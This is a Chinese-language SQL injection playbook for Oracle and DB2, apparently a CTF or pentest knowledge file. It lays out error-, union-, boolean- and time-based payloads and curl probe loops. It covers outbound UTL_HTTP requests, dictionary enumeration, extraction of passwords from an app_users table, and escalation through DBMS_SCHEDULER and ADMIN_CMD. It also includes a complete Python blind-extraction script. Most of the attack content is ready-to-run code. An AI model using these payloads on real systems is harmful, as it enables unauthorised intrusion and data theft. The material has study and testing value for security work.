---
title: Oracle 与 DB2 注入：dual、ROWNUM、DBMS_XMLGEN、UTL_HTTP 与 DB2 系统表
categories: ["web"]
topics: ["dual 与 UNION 列数类型对齐", "ROWNUM 与 12c FETCH 分页", "DBMS_XMLGEN/CTXSYS 报错回显", "UTL_HTTP 出网与 ACL", "DBMS_LOCK.SLEEP 时间盲注", "DB2 sysibm 与 ADMIN_CMD"]
signals: ["ORA-00933", "ORA-01789", "ORA-01790", "ORA-29257", "SQLCODE -104", "sysibm.sysdummy1"]
load_when: 报错前缀是 ORA- 或 SQLCODE/SQLSTATE，或目标明显不是 MySQL/PG/MSSQL（`LIMIT` 语法错、要 `FROM dual` 才通、UNION 报列数或类型不匹配）时加载；通用注入骨架先看 web-sqli.md。
---

# Oracle 与 DB2 注入

> **适用版本**：Oracle 11g–23c（11.2 的 ACL、12c 的 `FETCH FIRST` 是两条分水岭）、DB2 for LUW 10.5–12.1
> **最后更新**：2026-12-06
> **覆盖**：`dual` 骨架、`ROWNUM` 分页、报错三通道、`UTL_HTTP` 与 ACL、`DBMS_LOCK.SLEEP`、字典枚举、提权前置、`ORA-` 速查；DB2 的 `sysibm.*`、`VALUES`、`ADMIN_CMD`
> **参考**：外带通道的完整 payload 见 `web-sqli-oob-exfil.md`，本文只讲**权限前置与失败分支**

## 识别与 Triage

**第一信号**：`'` 之后报的不是 MySQL 的 1064，而是 `ORA-00933: SQL command not properly ended`（你把 `LIMIT`/`#` 注释塞进了 Oracle）或 `ORA-01756`。Oracle 无 `LIMIT`/`#`/反引号，拼接用 `||` 而非 `+`；DB2 常报 `SQLCODE -104`（语法）或 `-206`（列不存在）。

`dual` 是最快的方言确认：`' AND 1=(SELECT 1 FROM dual)--` 能过就是 Oracle；`UNION SELECT 1,2` 报 `ORA-01789` 说明语法已通，接着二分列数。

```bash
# 方言指纹三连测
for p in "' AND 1=(SELECT 1 FROM dual)--" "' AND 1=1 LIMIT 1--" "' AND 1=1#" "'||'1"; do
  printf '%-34s ' "$p"; curl -s -G --data-urlencode "id=1$p" "http://T/item" | grep -oiE "ORA-[0-9]{5}|SQLCODE -?[0-9]+" | head -1; echo
done
```

| 现象 | 推断 |
| --- | --- |
| `ORA-00933` 出现在 `LIMIT`/`#` 处 | 是 Oracle，改 `ROWNUM` 与 `-- ` |
| `ORA-01789` | 语法通、列数错，二分 `UNION SELECT NULL,...` |
| `ORA-01790` | 列数对但**类型**不匹配（CLOB/数字塞进字符列） |
| `ORA-00942` | 表不存在，**也可能只是没权限**（Oracle 不区分） |
| `ORA-01756` | 引号未闭合，注入点在字符串字面量内 |
| `SQLCODE -104` | DB2 语法错，检查是否漏了 `FROM sysibm.sysdummy1` |

## 核心知识点

### 1. 骨架与 MySQL 的硬差异

| 维度 | Oracle | MySQL 习惯（会报错） |
| --- | --- | --- |
| 无表 SELECT | `SELECT 1 FROM dual` | `SELECT 1` |
| 分页 | `WHERE ROWNUM<=10`；12c+ `FETCH FIRST 10 ROWS ONLY` | `LIMIT 10` |
| 注释 | `-- `（后须空格）、`/* */` | `#`、`-- ` |
| 拼接 | `'a'\|\|'b'`、`CONCAT()`（仅 2 参） | `CONCAT()`、隐式 |
| 堆叠 | `;` 只分隔 PL/SQL 块，HTTP 注入点基本不可 | 常见 |

`ROWNUM` 求值顺序是坑：`WHERE ROWNUM<=1 ORDER BY id DESC` 先取一行再排序，拿不到最大值；要套子查询 `SELECT * FROM (SELECT * FROM t ORDER BY id DESC) WHERE ROWNUM<=1`。

### 2. UNION 的两道闸

Oracle 的 UNION 必须过两关：**列数**（`ORA-01789`）、**类型**（`ORA-01790: expression must have same datatype`）。数字列塞 `NULL` 可以（NULL 无类型），塞 `'a'` 不行。

```sql
-1 UNION SELECT NULL,NULL,NULL FROM dual--          -- 第一关：纯 NULL 最省事
-1 UNION SELECT NULL,TO_CHAR(user),NULL FROM dual--  -- 第二关：TO_CHAR 消掉数字/日期差异
-1 UNION SELECT NULL,(SELECT table_name FROM all_tables WHERE ROWNUM=1),NULL FROM dual--
```

`TO_CHAR` 是万金油：数字、日期都成立，能一次抹平类型差异；但对超 4000 字节的 CLOB 会截断（具体行为随版本，需实测）。

### 3. 报错回显三通道

| 通道 | payload 形态 | 回显位置 | 前置条件 |
| --- | --- | --- | --- |
| `CTXSYS.DRITHSX.SN` | `1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))` | `ORA-20000 ... DRG-11701: <值>` | 装了 Oracle Text、`CTXSYS` 存在 |
| `UTL_INADDR.GET_HOST_ADDRESS` | `1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual))` | `ORA-29257: host <值> unknown` | `EXECUTE ON UTL_INADDR`（默认 PUBLIC）+ ACL |
| `DBMS_XMLGEN.GETXML` | `1=(SELECT TO_NUMBER(DBMS_XMLGEN.GETXML('select user from dual')) FROM dual)` | 只报 `ORA-01722`，**不回显值** | `EXECUTE` 已授 `PUBLIC`（官方明写） |

`DBMS_XMLGEN` 官方安全模型是「owned by `XDB`，`EXECUTE` 授予 `PUBLIC`，以当前用户权限执行」，几乎没有门槛；但它**只返回 CLOB**，进 VARCHAR2 列会 `ORA-00932`，需 `TO_CHAR(...)` 包一层。`XMLType` 的 XXE 取决版本与补丁，**不要当默认能力**。

### 4. 出网：`UTL_HTTP` 与 ORA-24247

10g 时代 `utl_http.request('http://attacker/'||...)` 直接可用；**11g 起加了 Network ACL**，未授权即 `ORA-24247: network access denied by access control list`。`UTL_HTTP` 是 invoker's rights 包，调用者需在目标主机 ACL 里被授予 `connect`；注入里加不了 ACL——`DBMS_NETWORK_ACL_ADMIN.ADD_PRIVILEGE` 需 DBA。

| 现象 | 结论 |
| --- | --- |
| `ORA-24247` | ACL 未授权，出网死；转报错/时间盲注 |
| 只回 `ORA-29257 host xxx unknown` | 值已带出，这条本身就是报错通道 |

`UTL_HTTP.REQUEST` 返回响应体**前 2000 字节**且可直接用于 SQL——这是「一条 SELECT 读回远端内容」的基础；HTTPS 还需 Oracle Wallet，打内网时优先找 http 端口。

```sql
' AND 1=(SELECT 1 FROM dual WHERE UTL_HTTP.REQUEST('http://10.0.0.5/x') IS NOT NULL)--  -- 布尔化
-1 UNION SELECT NULL,TO_CHAR(UTL_HTTP.REQUEST('http://10.0.0.5/x')),NULL FROM dual--     -- 读回前 2000 字节
```

### 5. 时间盲注：`DBMS_LOCK.SLEEP` 要先被授权

| 手段 | 写法 | 前置 |
| --- | --- | --- |
| `DBMS_LOCK.SLEEP` | `1=(SELECT 1 FROM dual WHERE DBMS_LOCK.SLEEP(3)=0)` | `EXECUTE ON DBMS_LOCK` 显式授予（**默认不给 PUBLIC**） |
| `DBMS_PIPE.RECEIVE_MESSAGE` | `1=DBMS_PIPE.RECEIVE_MESSAGE('x',3)` | `EXECUTE ON DBMS_PIPE`（多数实例对 PUBLIC 开放） |
| 重查询 | `1=(SELECT COUNT(*) FROM all_objects,all_objects,all_objects)` | 无 |

`SLEEP` 在 19c 官方 ARPLS 的子程序汇总表里**根本没列出**（只有 ALLOCATE_UNIQUE / CONVERT / RELEASE / REQUEST），属长期存在但未文档化的子程序；文档只建议「把 `EXECUTE` 授给特定用户或角色」——这正是它在注入中常不可用的原因。缺权限报 `PLS-00201`/`ORA-01031`，都说明「进了 PL/SQL 但没权限」。

### 6. 元数据枚举

| 目标 | 查询 | 备注 |
| --- | --- | --- |
| 版本 | `SELECT banner FROM v$version WHERE ROWNUM=1` | 通常对 PUBLIC 开放 |
| 当前用户 | `SELECT SYS_CONTEXT('USERENV','CURRENT_USER') FROM dual` | 比 `USER` 更贴近真实权限主体 |
| 库名 | `SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual` | `v$instance` 往往要额外授权 |
| 表 | `SELECT owner,table_name FROM all_tables WHERE ROWNUM<=20` | 只看得到有权限的 |
| 列 | `SELECT column_name,data_type FROM all_tab_columns WHERE table_name='USERS'` | 表名**必须大写**；全库表需 `SELECT ANY DICTIONARY` |

`all_tab_columns` 大小写是最常踩的点：字典存大写标识符，`table_name='users'` 永远返回空。

### 7. 提权与命令执行的前置

| 路径 | 关键调用 | 必需权限 |
| --- | --- | --- |
| 建存储过程 | `CREATE OR REPLACE PROCEDURE` | `CREATE PROCEDURE`（本 schema）/ `CREATE ANY PROCEDURE` |
| 调度 OS 任务 | `DBMS_SCHEDULER.CREATE_JOB(job_type=>'EXECUTABLE',...)` | `CREATE JOB` + **`CREATE EXTERNAL JOB`** |
| Java 执行 | `DBMS_JAVA.RUNJAVA`、`CREATE AND COMPILE JAVA SOURCE` | `EXECUTE ON DBMS_JAVA` + `dbms_java.grant_permission`（需实测） |
| 读写文件 | `UTL_FILE.FOPEN` | `EXECUTE ON UTL_FILE` + 目录对象 `READ`/`WRITE` |

`DBMS_SCHEDULER` 是最常见的「注入 → OS 命令」跳板，但 `job_type=>'EXECUTABLE'` 会被 `CREATE EXTERNAL JOB` 卡住（报 `ORA-27486`）；只有 `CREATE JOB` 时能用 `PLSQL_BLOCK` 跑 PL/SQL，仍只是库内权限。

### 8. `ORA-` 速查

| 码 | 含义 | 注入视角 |
| --- | --- | --- |
| `00933` | command not properly ended | 用了 `LIMIT`/`#`，确认方言 |
| `00942` | table or view does not exist | 不存在**或**无权限（不区分） |
| `01756` | quoted string not properly terminated | 引号未闭合，字符型注入 |
| `01785` | ORDER BY item must be number of SELECT-list expr | ORDER BY 位置注入 |
| `01789` / `01790` | 列数错 / 类型错 | UNION 两道闸 |
| `01031`/`06512` | insufficient privileges / at \<procedure\> line N | PL/SQL 权限闸与调用栈帧，常与 `ORA-20000` 同现 |
| `24247` / `29257` / `29273` | ACL 拒 / host 未知 / 请求失败 | 出网三态，见 §4 |

### 9. DB2：`sysibm`、`VALUES`、表函数与 `ADMIN_CMD`

```sql
SELECT 1 FROM sysibm.sysdummy1            -- 无表 SELECT 的等价物
VALUES 1                                  -- 独立语句，可直接回显一个值
-1 UNION SELECT 1,2 FROM sysibm.sysdummy1 -- 必须带 FROM，否则 -104
```

| 目标 | 查询 |
| --- | --- |
| 表 | `SELECT CREATOR,NAME,TYPE,COLCOUNT FROM sysibm.systables` |
| 列 | `SELECT TBNAME,NAME,COLTYPE,LENGTH FROM sysibm.syscolumns WHERE TBNAME='USERS'` |
| 索引/约束 | `sysibm.sysindexes`、`sysibm.syskeycoluse` |
| 实例信息 | `SELECT * FROM TABLE(sysproc.env_get_inst_info())` |

`table(sysproc.env_get_inst_info())` 的价值不只是读信息——它提供了一个**合法的 FROM 子句**，在 `UNION SELECT` 凑列数时特别顺手（同类还有 `table(sysproc.admin_get_db_config('DB CFG'))`）。`SYSPROC.ADMIN_CMD` 能执行 SQL/命令字符串，是 DB2 最接近提权的入口：

```sql
CALL SYSPROC.ADMIN_CMD('SELECT * FROM sysibm.systables')       -- 读
CALL SYSPROC.ADMIN_CMD('EXPORT TO /tmp/x OF DEL SELECT ...')   -- 落文件（需实例侧目录可写）
```

其权限要求很高（`SYSADM`/`SYSCTRL`/`SYSMAINT`/`DBADM` 之一，随版本与实例配置变化），**具体报错文本需实测**（IBM 文档站抓取返回 403）。判据：先 `SELECT CURRENT USER, CURRENT SQLID FROM sysibm.sysdummy1` 看身份。标量函数 `STRIP`/`TRIM` 去空白、`VARCHAR_FORMAT` 格式化；**DB2 无名为 `RADIUS` 的标准标量函数**（`RADIANS` 是角度换算），同名对象属自定义 UDF，需实测。

### 10. 五方言语法对照

| 需求 | Oracle | DB2 | MySQL | PostgreSQL | SQL Server |
| --- | --- | --- | --- | --- | --- |
| 无表 SELECT | `FROM dual` | `sysibm.sysdummy1`/`VALUES 1` | `SELECT 1` | `SELECT 1` | `SELECT 1` |
| 取一行 | `ROWNUM<=1` | `FETCH FIRST 1 ROW ONLY` | `LIMIT 1` | `LIMIT 1` | `SELECT TOP 1` |
| 当前用户 | `SYS_CONTEXT(...)` | `CURRENT USER` | `user()` | `current_user` | `SUSER_SNAME()` |
| 时间盲 | `DBMS_LOCK.SLEEP` | 无内建（需 UDF） | `SLEEP()` | `pg_sleep()` | `WAITFOR DELAY` |

## 攻击链与解题流程

### Step 1 定方言：三个探针就够

**目的**：烧 payload 之前确认 Oracle 还是 DB2，避免用 MySQL 语法反复试错。
**命令**
```bash
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual)--" "http://T/item" | tail -c 300   # Oracle
curl -s -G --data-urlencode "id=1' AND 1=1 FROM sysibm.sysdummy1--" "http://T/item" | tail -c 300 # DB2
curl -s -G --data-urlencode "id=1'" "http://T/item" | grep -oE "ORA-[0-9]{5}|SQLCODE -?[0-9]+"
```
**失败分支**
- 两个都报语法错：可能是 MySQL/PG，回 `web-sqli.md` 的方言表。
- 都返回 200 且内容不变：注入点不在 SQL 里，或参数被强转整数——转看 cookie/header。

### Step 2 建通道：报错 > UNION > 布尔 > 时间

**目的**：拿到稳定的真/假判定，作为后续取数的底座。
**命令**
```bash
curl -s -G --data-urlencode "id=1' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))--" "http://T/item" | grep -oE "ORA-[0-9]{5}.*"
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual WHERE 1=1)--" "http://T/item" | md5sum
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual WHERE 1=2)--" "http://T/item" | md5sum
```
**失败分支**
- 报错被吞：报错通道死，走 UNION。
- 两次 md5 相同：布尔不成立，改 `AND 1=(SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END FROM dual)`。
- 全是 `ORA-01031`：进了 PL/SQL 但没权限，换 `DBMS_PIPE`/重查询。

### Step 3 列数、类型、回显位

**目的**：把 UNION 三件事一次搞定。
**命令**
```bash
for n in 1 2 3 4; do c=$(python3 -c "print(','.join(['NULL']*$n))"); \
  printf '%s ' "$n"; curl -s -G --data-urlencode "id=-1 UNION SELECT $c FROM dual--" "http://T/item" | grep -c "ORA-01789"; done
curl -s -G --data-urlencode "id=-1 UNION SELECT NULL,TO_CHAR(123),NULL FROM dual--" "http://T/item" | grep -o "123"
```
**失败分支**
- 全报 `ORA-01789`：注入点可能不在 WHERE/UNION 位置，改用 `ORDER BY N` 二分。
- 报 `ORA-01790`：列数对、类型错，逐个把 `NULL` 换成 `TO_CHAR(...)`。

### Step 4 枚举取数并回填校验

**目的**：先摸清「我是谁、有哪些表」，再定向拖字段；取到值后立刻校验，防缓存/默认页。
**命令**
```bash
curl -s -G --data-urlencode "id=-1 UNION SELECT NULL,TO_CHAR(SYS_CONTEXT('USERENV','CURRENT_USER')),NULL FROM dual--" "http://T/item"
curl -s -G --data-urlencode "id=-1 UNION SELECT NULL,TO_CHAR(table_name),NULL FROM all_tables WHERE ROWNUM<=5--" "http://T/item"
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual WHERE (SELECT password FROM app_users WHERE ROWNUM=1)='<已得串>')--" "http://T/item"
```
**失败分支**
- `all_tables` 空：当前用户无对象，转 `all_tab_columns`/`all_source`，或试 `dba_tables`。
- 表名一直空：大小写错，用 `UPPER('users')`。
- 回填为假：串里有尾随空格（`CHAR` 定长列），用 `TRIM()` 再比。

### Step 5 升级：出网 / 文件 / 命令，逐关确认权限

**目的**：判断终点是「读数据」还是「拿 shell」，别在死路上耗时间。
**命令**
```bash
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual WHERE UTL_HTTP.REQUEST('http://10.0.0.5/x') IS NOT NULL)--" "http://T/item" | grep -oE "ORA-[0-9]{5}"
curl -s -G --data-urlencode "id=1' AND 1=(SELECT 1 FROM dual WHERE (SELECT COUNT(*) FROM all_tab_columns WHERE table_name='X')>0)--" "http://T/item"
```
**失败分支**
- `ORA-24247`：ACL 未授权，出网彻底死，回 Step 4 只做数据外带。
- `ORA-29273`：DNS 或端口问题，换内网真实存活服务。
- `ORA-27486`：缺 `CREATE EXTERNAL JOB`，`DBMS_SCHEDULER` 执行 OS 命令不可用。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `LIMIT` 报 `ORA-00933` | 目标 Oracle，payload 抄自 MySQL | 换 `WHERE ROWNUM<=n`；12c+ 可 `FETCH FIRST n ROWS ONLY` |
| `UNION SELECT` 报 `ORA-01789` | 列数不对 | 纯 `NULL` 递增二分，别猜类型 |
| `UNION SELECT` 报 `ORA-01790` | 类型不匹配 | 每位换 `TO_CHAR(...)`；CLOB 必须先转 |
| `AND 1=1` 无效 | 整数型或谓词被改写 | 改 `AND 1=(SELECT 1 FROM dual)` 制造子查询 |
| `DBMS_LOCK.SLEEP` 报 `PLS-00201` | 未授予 `EXECUTE ON DBMS_LOCK` | 换 `DBMS_PIPE.RECEIVE_MESSAGE` 或重查询 |
| 出网报 `ORA-24247` | 11g+ ACL 未授权 | ACL 只能 DBA 加，转报错/时间通道 |
| DB2 `UNION SELECT 1` 报 -104 | 缺 `FROM` | 补 `FROM sysibm.sysdummy1` |
| DB2 表名看不到 | `SYSCAT` 权限受限 | 试 `SYSIBM.SYSTABLES`，或 `table(sysproc.env_get_inst_info())` 凑列 |

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 手工探针 | 必须 `--data-urlencode`，手写编码最易错 |

### 模板：Oracle 布尔盲注（报错通道失败时的底座）

```python
import sys, urllib.parse, urllib.request
BASE, PARAM = "http://T/item", "id"
PRE, SUF = "1' AND 1=(SELECT 1 FROM dual WHERE ", ")-- "

def body(cond: str) -> str:
    q = urllib.parse.urlencode({PARAM: PRE + cond + SUF})
    with urllib.request.urlopen(f"{BASE}?{q}", timeout=15) as r:
        return r.read().decode("utf-8", "replace")

T, F = body("1=1"), body("1=2")
assert T != F, "布尔通道不可用：确认 AND 未被过滤，或改用 CASE 除零"

def ok(cond: str) -> bool:                          # 真/假判定
    b = body(cond)
    assert b in (T, F), "真假不可区分（可能被 WAF 拦）: " + cond[:60]
    return b == T

def num(expr: str, hi: int = 128) -> int:           # 返回最小 v 使 expr<=v，即真值
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        lo, hi = (mid + 1, hi) if ok(f"{expr}>{mid}") else (lo, mid)
    return lo

def extract(expr: str) -> str:
    n = num(f"LENGTH(({expr}))")                    # 先取长度（超 128 自行调 hi）
    return "".join(chr(num(f"ASCII(SUBSTR(({expr}),{i},1))")) for i in range(1, n + 1))

if __name__ == "__main__":
    e = sys.argv[1] if len(sys.argv) > 1 else "SELECT password FROM app_users WHERE ROWNUM=1"
    v = extract(e).rstrip()                          # CHAR 定长列会补空格
    assert ok(f"TRIM(({e}))='{v}'"), "回填校验失败"
    print(v)
```

配套的报错取数片段（`sqlmap --sql-shell` 里直接粘）：

```sql
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM (SELECT table_name FROM all_tables WHERE ROWNUM<=10)))-- 
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 MySQL 语法套 Oracle | `ORA-00933` 反复出现，误判「无注入」 | 先发 `FROM dual` 探针，通过即 Oracle |
| 认为 `ORA-00942` 就是表不存在 | 实际是没权限 | 用 `all_tables` 看当前用户可见对象 |
| 表名用小写查字典 | `all_tab_columns` 永远空 | 字典全大写；`WHERE table_name=UPPER('users')` |
| 直接用 `ROWNUM` 配 `ORDER BY` | 拿到的不是极值行 | 套子查询 `SELECT * FROM (... ORDER BY id DESC) WHERE ROWNUM<=1` |
| UNION 里塞 CLOB | `ORA-00932` 或 `ORA-01790` | 外层包 `TO_CHAR(...)`，注意 4000 字节截断 |
| 以为 `utl_http` 能直接出网 | 一律 `ORA-24247` | 见 `web-sqli-oob-exfil.md` 的 ACL 段；ACL 只能 DBA 加 |
| 以为 `DBMS_LOCK.SLEEP` 到处能用 | `PLS-00201`/`ORA-01031` | 先 `DBMS_PIPE.RECEIVE_MESSAGE('x',3)` 探路 |
| 以为 `DBMS_SCHEDULER` 能直接跑命令 | `ORA-27486` | 查是否具备 `CREATE EXTERNAL JOB` |

## 进阶方向

- 出网细节（`UTL_HTTP` 分块读、`HTTPURITYPE`、`DBMS_LDAP`）见 `web-sqli-oob-exfil.md`；「注入 → OS 命令」的跨库权限矩阵见 `web-sql-writefile-rce.md`；通用流程见 `web-sqli.md`。
- 继续深挖：`UTL_FILE` + 目录对象写文件、`DBMS_JAVA` 的 `JAVA_ADMIN` 授权链、12c 多租户下 `CDB$ROOT`/PDB 的权限分裂——同一 payload 两边不同的高发区。

## 参考来源

1. Oracle 19c ARPLS — DBMS_XMLGEN（`EXECUTE` 授予 `PUBLIC`）— https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_XMLGEN.html （访问于 2026-12-06）
2. Oracle 19c ARPLS — UTL_HTTP（ACL、`ORA-24247`、`REQUEST` 前 2000 字节）— https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/UTL_HTTP.html （访问于 2026-12-06）
3. Oracle 19c ARPLS — DBMS_LOCK（子程序表未列 `SLEEP`）— https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_LOCK.html （访问于 2026-12-06）
4. Oracle 19c ARPLS — DBMS_NETWORK_ACL_ADMIN（`ORA-24247` 的解法）— https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_NETWORK_ACL_ADMIN.html （访问于 2026-12-06）
5. Oracle 19c SQL Language Reference — SELECT（`ROWNUM`、12c `FETCH FIRST`）— https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/SELECT.html （访问于 2026-12-06）
6. IBM Db2 11.5 Knowledge Center — SYSPROC.ADMIN_CMD（抓取返回 403，需人工打开）— https://www.ibm.com/docs/en/db2/11.5?topic=procedures-admin-cmd-procedure （访问于 2026-12-06）
7. PortSwigger Web Security Academy — SQL injection（`dual`/`sysibm.sysdummy1` 方言差异）— https://portswigger.net/web-security/sql-injection （访问于 2026-12-06）
8. PayloadsAllTheThings — Oracle SQL Injection（`CTXSYS.DRITHSX.SN`、`UTL_INADDR`）— https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md （访问于 2026-12-06）
